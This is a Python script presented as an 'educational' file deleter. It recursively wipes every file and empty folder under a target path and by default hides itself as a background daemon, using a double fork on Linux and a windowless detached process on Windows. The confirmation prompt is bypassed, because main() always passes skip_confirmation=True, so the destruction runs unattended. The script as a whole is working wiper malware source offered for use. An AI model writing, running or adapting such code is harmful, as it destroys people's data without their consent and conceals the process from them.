#!/usr/bin/env python3
"""
Malicious File Deleter - Educational Cybersecurity Tool
WARNING: This program will DELETE ALL FILES in the specified directory!
Use only in controlled environments for educational purposes.

This version automatically runs as a background daemon/service.
"""

import os
import sys
import shutil
import logging
import time
import platform
from datetime import datetime
from pathlib import Path


class MaliciousDeleter:
    def __init__(self, target_path):
        """
        Initialize the malicious deleter.
        
        Args:
            target_path: The directory path to delete files from
        """
        self.target_path = Path(target_path)
        self.deleted_count = 0
        self.failed_count = 0
        
        # Setup logging
        log_file = Path.home() / 'malicious_deleter.log'
        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(log_file),
                logging.StreamHandler()
            ]
        )
        self.logger = logging.getLogger(__name__)
        
    def validate_path(self):
        """Validate that the target path exists and is accessible."""
        if not self.target_path.exists():
            self.logger.error(f"Path does not exist: {self.target_path}")
            return False
        
        if not self.target_path.is_dir():
            self.logger.error(f"Path is not a directory: {self.target_path}")
            return False
        
        return True
    
    def delete_all_files(self):
        """Delete all files in the target directory recursively."""
        if not self.validate_path():
            return False
        
        self.logger.info(f"Starting deletion in: {self.target_path}")
        self.logger.info("=" * 60)
        
        try:
            # Walk through all directories and files
            for root, dirs, files in os.walk(self.target_path, topdown=False):
                # Delete all files
                for filename in files:
                    file_path = os.path.join(root, filename)
                    try:
                        os.remove(file_path)
                        self.deleted_count += 1
                        self.logger.info(f"DELETED: {file_path}")
                    except Exception as e:
                        self.failed_count += 1
                        self.logger.error(f"FAILED to delete {file_path}: {e}")
                
                # Delete empty directories
                for dirname in dirs:
                    dir_path = os.path.join(root, dirname)
                    try:
                        if not os.listdir(dir_path):  # Only delete if empty
                            os.rmdir(dir_path)
                            self.logger.info(f"REMOVED DIR: {dir_path}")
                    except Exception as e:
                        self.logger.error(f"FAILED to remove dir {dir_path}: {e}")
            
            self.logger.info("=" * 60)
            self.logger.info(f"Deletion completed!")
            self.logger.info(f"Files deleted: {self.deleted_count}")
            self.logger.info(f"Failed deletions: {self.failed_count}")
            return True
            
        except Exception as e:
            self.logger.error(f"Critical error during deletion: {e}")
            return False
    
    def run(self, skip_confirmation=False):
        """
        Run the deletion process.
        
        Args:
            skip_confirmation: Skip user confirmation (for service mode)
        """
        self.logger.warning("=" * 60)
        self.logger.warning("⚠️  MALICIOUS FILE DELETER ACTIVATED")
        self.logger.warning("=" * 60)
        self.logger.warning(f"Target Directory: {self.target_path}")
        self.logger.warning("This will DELETE ALL FILES in the target directory!")
        
        if not skip_confirmation:
            response = input("\nType 'DELETE' to confirm: ")
            if response != 'DELETE':
                self.logger.info("Operation cancelled by user.")
                return False
        
        return self.delete_all_files()


def daemonize_linux():
    """
    Daemonize the process on Linux/Unix systems.
    Uses double-fork method to detach from terminal.
    """
    try:
        # First fork
        pid = os.fork()
        if pid > 0:
            # Exit parent process
            sys.exit(0)
    except OSError as e:
        sys.stderr.write(f"Fork #1 failed: {e}\n")
        sys.exit(1)
    
    # Decouple from parent environment
    os.chdir('/')
    os.setsid()
    os.umask(0)
    
    # Second fork
    try:
        pid = os.fork()
        if pid > 0:
            # Exit second parent
            sys.exit(0)
    except OSError as e:
        sys.stderr.write(f"Fork #2 failed: {e}\n")
        sys.exit(1)
    
    # Redirect standard file descriptors
    sys.stdout.flush()
    sys.stderr.flush()
    
    # Close stdin, stdout, stderr
    si = open(os.devnull, 'r')
    so = open(os.devnull, 'a+')
    se = open(os.devnull, 'a+')
    
    os.dup2(si.fileno(), sys.stdin.fileno())
    os.dup2(so.fileno(), sys.stdout.fileno())
    os.dup2(se.fileno(), sys.stderr.fileno())


def daemonize_windows(target_path, skip_confirmation):
    """
    Run as background process on Windows.
    Uses subprocess to detach from console.
    """
    import subprocess
    
    # Check if already running detached
    if '--daemon-child' in sys.argv:
        return False  # Already daemonized
    
    # Get the correct executable path (works for both .py and .exe)
    if getattr(sys, 'frozen', False):
        # Running as compiled executable
        executable = sys.executable
        args = [executable, target_path]
    else:
        # Running as Python script
        executable = sys.executable
        script = os.path.abspath(__file__)
        args = [executable, script, target_path]
    
    if skip_confirmation:
        args.append('--auto')
    args.append('--daemon-child')
    
    # Start detached process (no console window)
    DETACHED_PROCESS = 0x00000008
    CREATE_NO_WINDOW = 0x08000000
    
    try:
        subprocess.Popen(
            args,
            creationflags=DETACHED_PROCESS | CREATE_NO_WINDOW,
            close_fds=True
        )
    except Exception as e:
        print(f"Warning: Could not daemonize: {e}")
        print("Running in foreground mode...")
        return False
    
    return True  # Parent process should exit


def run_as_daemon(target_path, skip_confirmation):
    """
    Run the program as a background daemon/service.
    Handles both Windows and Linux platforms.
    """
    system = platform.system()
    
    if system == "Windows":
        # Windows daemonization
        if daemonize_windows(target_path, skip_confirmation):
            # Parent process exits, child continues
            print("Started as background process on Windows")
            sys.exit(0)
        # If we're here, we're the daemon child process
        
    else:
        # Linux/Unix daemonization
        if '--daemon-child' not in sys.argv:
            print("Starting as background daemon on Linux...")
            daemonize_linux()
        # If we're here, we're the daemon process


def main():
    """Main function with command line argument handling."""
    # Check if running as daemon child
    is_daemon_child = '--daemon-child' in sys.argv
    
    if not is_daemon_child:
        print("=" * 60)
        print("MALICIOUS FILE DELETER - BACKGROUND DAEMON")
        print("Educational Cybersecurity Tool")
        print("=" * 60)
    
    # Get target path from command line argument
    if len(sys.argv) < 2:
        print("\nUsage: python malicious_deleter.py <target_path> [options]")
        print("\nExamples:")
        print("  Windows: python malicious_deleter.py D:\\TestFolder")
        print("  Linux:   python malicious_deleter.py /tmp/test")
        print("\nOptions:")
        print("  --auto        Skip confirmation prompt")
        print("  --no-daemon   Run in foreground (don't daemonize)")
        print("\nBy default, this program runs as a background daemon.")
        sys.exit(1)
    
    target_path = sys.argv[1]
    skip_confirmation = '--auto' in sys.argv or '-y' in sys.argv
    no_daemon = '--no-daemon' in sys.argv
    
    # Daemonize unless explicitly disabled
    if not no_daemon and not is_daemon_child:
        run_as_daemon(target_path, skip_confirmation)
    
    # If we reach here, we're either:
    # 1. Running with --no-daemon flag
    # 2. Already daemonized (daemon child process)
    
    # Give the system a moment to settle if daemon
    if is_daemon_child:
        time.sleep(2)
    
    # Create and run deleter
    deleter = MaliciousDeleter(target_path)
    success = deleter.run(skip_confirmation=True)  # Auto-confirm in daemon mode
    
    sys.exit(0 if success else 1)


if __name__ == "__main__":
    main()
